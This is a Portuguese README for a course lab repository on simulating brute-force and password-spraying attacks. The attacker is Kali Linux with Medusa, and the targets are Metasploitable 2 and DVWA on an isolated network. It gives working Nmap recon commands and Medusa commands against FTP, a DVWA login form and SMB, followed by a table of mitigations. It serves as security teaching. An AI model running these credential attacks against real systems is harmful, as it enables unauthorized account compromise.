# 🔐 Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Badge Lab](https://img.shields.io/badge/Lab-Kali%20Linux%20%2B%20Metasploitable%202-blue)
![Badge Tool](https://img.shields.io/badge/Ferramenta-Medusa-red)
![Badge Purpose](https://img.shields.io/badge/Fins-Educacional%20%2F%20DIO-green)
![Badge License](https://img.shields.io/badge/Licen%C3%A7a-MIT-lightgrey)

Repositório desenvolvido como entrega prática do desafio da **DIO (Digital Innovation One)**: documentação técnica, wordlists simples, scripts auxiliares e recomendações de mitigação para simulação controlada de ataques de **força bruta** e **password spraying** com **Kali Linux** e **Medusa** contra ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**).

> [!CAUTION]
> **Aviso Ético e Legal:** Todo o conteúdo deste repositório tem finalidade **estritamente educacional** e deve ser executado **exclusivamente em ambiente de laboratório controlado e isolado** (máquinas virtuais locais sem exposição à internet). A execução de testes de intrusão sem autorização expressa é ilegal.

---

## 🎯 Objetivos de Aprendizagem

- Compreender o funcionamento de ataques de força bruta e *password spraying* em diferentes protocolos e aplicações (**FTP**, **HTTP/Formulários Web** e **SMB**).
- Configurar um laboratório isolado no **VirtualBox** com **Kali Linux** (atacante) e **Metasploitable 2 / DVWA** (alvo).
- Utilizar o **Nmap** para reconhecimento de serviços e o **Medusa** para auditoria automatizada de credenciais.
- Validar acessos obtidos de forma controlada para comprovar o risco.
- Propor e documentar **medidas de mitigação e hardening** (visão Blue Team).

---

## 🏗️ Arquitetura do Ambiente

O laboratório utiliza duas máquinas virtuais configuradas em rede isolada (**Host-Only / Rede Exclusiva de Hospedeiro**) no VirtualBox, garantindo que o tráfego de ataque permaneça restrito ao ambiente local.

```mermaid
flowchart LR
    K["Kali Linux (Atacante)<br/>Ex.: 192.168.56.101<br/>Nmap, Medusa, smbclient, ftp"] -- "Rede VirtualBox Host-Only<br/>(192.168.56.0/24)" --> M["Metasploitable 2 (Alvo)<br/>Ex.: 192.168.56.102<br/>FTP (21), HTTP/DVWA (80), SMB (139/445)"]
```

> 📖 Veja o passo a passo completo de configuração de rede e preparação das VMs em [docs/setup-ambiente.md](docs/setup-ambiente.md).

---

## 📂 Estrutura do Repositório

```text
.
├── README.md                  # Documentação principal do projeto
├── LICENSE                    # Licença MIT
├── .gitignore                 # Arquivos ignorados pelo Git
├── docs/
│   ├── setup-ambiente.md      # Guia de configuração VirtualBox (Host-Only) e DVWA
│   ├── mitigacoes.md          # Guia detalhado de defesa e hardening
│   └── entrega-dio.md         # Modelo de descrição para entrega na plataforma DIO
├── images/
│   ├── README.md                      # Índice das evidências visuais
│   ├── 01-virtualbox-host-only.png    # Simulação da rede Host-Only no VirtualBox
│   ├── 02-nmap-reconhecimento.png     # Simulação do reconhecimento com Nmap
│   ├── 03-medusa-ftp.png              # Simulação de força bruta FTP + validação
│   ├── 04-medusa-dvwa.png             # Simulação de automação no DVWA (web-form)
│   └── 05-medusa-smb.png              # Simulação de enumeração e password spraying SMB
├── scripts/
│   ├── recon.sh               # Script de reconhecimento inicial com Nmap
│   └── run_medusa_lab.sh      # Script parametrizado com os cenários do Medusa
└── wordlists/
    ├── users.txt              # Wordlist de usuários para laboratório
    ├── passwords.txt          # Wordlist de senhas fracas para FTP/SMB
    └── dvwa_passwords.txt     # Wordlist enxuta para testes no DVWA
```

---

## 🔍 Etapa 1: Reconhecimento Inicial (Nmap)

Antes de executar testes de credenciais, identificamos o IP do alvo e os serviços ativos na rede do laboratório:

```bash
# Descoberta de hosts na rede Host-Only
nmap -sn 192.168.56.0/24

# Varredura de portas e versões de serviços relevantes (FTP, HTTP, SMB)
nmap -sV -sC -p 21,80,139,445 192.168.56.102
```

Você também pode executar o script auxiliar incluído neste repositório:

```bash
chmod +x scripts/recon.sh
./scripts/recon.sh 192.168.56.102
```

---

## ⚔️ Etapa 2: Cenários de Ataque Simulados com Medusa

> [!NOTE]
> Substitua `192.168.56.102` pelo IP atribuído à sua VM **Metasploitable 2** na rede Host-Only.

### 1. Força Bruta em FTP (Porta 21)

O protocolo **FTP** transmite credenciais em texto claro e, por padrão, não possui proteção contra múltiplas tentativas de autenticação.

**Comando Medusa:**

```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp \
       -t 4
```

- `-h`: IP do host alvo.
- `-U` / `-P`: caminhos das wordlists de usuários e senhas.
- `-M ftp`: módulo FTP do Medusa.
- `-t 4`: número de threads simultâneas.

**Validação do acesso:**

```bash
ftp 192.168.56.102
# Inserir o usuário e senha encontrados (ex.: msfadmin / msfadmin)
```

---

### 2. Automação de Tentativas em Formulário Web (DVWA)

O **DVWA (Damn Vulnerable Web Application)** roda no servidor web do Metasploitable 2 (ex.: `http://192.168.56.102/dvwa/`). Para testar o módulo **Brute Force** do DVWA (com nível de segurança definido como `low`):

1. Acesse o DVWA pelo navegador no Kali Linux (`admin` / `password`), vá em **DVWA Security** e defina como **Low**.
2. Copie o valor do cookie `PHPSESSID` nas ferramentas de desenvolvedor do navegador (`F12` → *Application/Storage* → *Cookies*).
3. Inspecione o método do formulário em `/dvwa/vulnerabilities/brute/` (`GET` no desafio Brute Force do DVWA, ou `POST` na tela `/dvwa/login.php`).

**Comando Medusa (módulo `web-form`):**

```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/dvwa_passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=SEU_PHPSESSID_AQUI"
```

> [!TIP]
> Se o formulário testado usar método `POST` (como `/dvwa/login.php`), ajuste `FORM` para `"/dvwa/login.php"` e `FORM-DATA` para `"post?username=&password=&Login=Login"`, observando sempre a mensagem exata de erro retornada pela página para configurar o `DENY-SIGNAL`.

**Validação do acesso:**

- Testar a credencial encontrada manualmente no formulário do DVWA no navegador e confirmar a mensagem *"Welcome to the password protected area admin"*.

---

### 3. Enumeração de Usuários e Password Spraying em SMB (Portas 139/445)

Em cenários **SMB**, testar várias senhas por usuário rapidamente pode disparar bloqueios de conta (*account lockout*). A técnica de **Password Spraying** inverte a lógica: testa uma ou poucas senhas comuns contra uma lista de usuários enumerados.

**Enumeração prévia de usuários SMB:**

```bash
# Via script NSE do Nmap
nmap --script smb-enum-users.nse -p 139,445 192.168.56.102

# Ou via enum4linux
enum4linux -U 192.168.56.102
```

**Password Spraying com Medusa (`smbnt`):**

```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -p password \
       -M smbnt \
       -m GROUP:LOCAL
```

*(Para testar múltiplas senhas em sequência controlada, pode-se usar `-P wordlists/passwords.txt` ajustando `-t 1` para reduzir ruído).*

**Validação do acesso:**

```bash
# Listar compartilhamentos disponíveis com a credencial obtida
smbclient -L //192.168.56.102 -U msfadmin
```

---

## 🛡️ Etapa 3: Medidas de Mitigação e Prevenção

A execução dos testes evidencia por que credenciais fracas e ausência de limitação de taxa representam risco crítico. As principais contramedidas incluem:

| Vetor | Risco Observado | Mitigação Recomendada |
| :--- | :--- | :--- |
| **Autenticação Geral** | Senhas previsíveis (`password`, `123456`, usuário=senha) | Política de senhas fortes/longas (*passphrases*), **MFA (Autenticação Multifator)** e auditoria periódica. |
| **FTP (Porta 21)** | Credenciais em texto claro e tentativas ilimitadas | Substituir FTP por **SFTP** (via SSH) ou **FTPS**; restringir acesso por firewall e aplicar **Fail2ban**. |
| **Aplicações Web** | Automação irrestrita de requisições de login | **Rate limiting**, bloqueio temporário progressivo, **CAPTCHA** após N falhas, tokens anti-CSRF e **WAF**. |
| **SMB (139/445)** | Enumeração anônima e *password spraying* | Desabilitar **SMBv1**, exigir **SMB Signing**, bloquear enumeração anônima (`restrict anonymous`), aplicar *account lockout* balanceado e monitorar logs de eventos. |

> 📖 Confira o detalhamento técnico e exemplos de configuração defensiva em [docs/mitigacoes.md](docs/mitigacoes.md).

---

## 📸 Evidências Simuladas do Laboratório

> [!NOTE]
> As imagens abaixo são **capturas simuladas ilustrativas** do fluxo completo em laboratório controlado (`192.168.56.101` → `192.168.56.102`), demonstrando a saída esperada em cada etapa.

### 1. Rede Host-Only no VirtualBox
![Simulação VirtualBox Host-Only](images/01-virtualbox-host-only.png)

### 2. Reconhecimento Inicial com Nmap
![Simulação Reconhecimento Nmap](images/02-nmap-reconhecimento.png)

### 3. Força Bruta em FTP e Validação
![Simulação Medusa FTP](images/03-medusa-ftp.png)

### 4. Automação em Formulário Web (DVWA)
![Simulação Medusa DVWA](images/04-medusa-dvwa.png)

### 5. Enumeração de Usuários e Password Spraying em SMB
![Simulação Medusa SMB](images/05-medusa-smb.png)

Veja o índice completo em [`images/README.md`](images/README.md).

---

## 📚 Referências Oficiais

- [Kali Linux – Documentação Oficial](https://www.kali.org/docs/)
- [Medusa – Manual e Parâmetros](https://www.kali.org/tools/medusa/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [OWASP – Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)

---

## 📄 Licença

Este projeto está licenciado sob a licença [MIT](LICENSE).
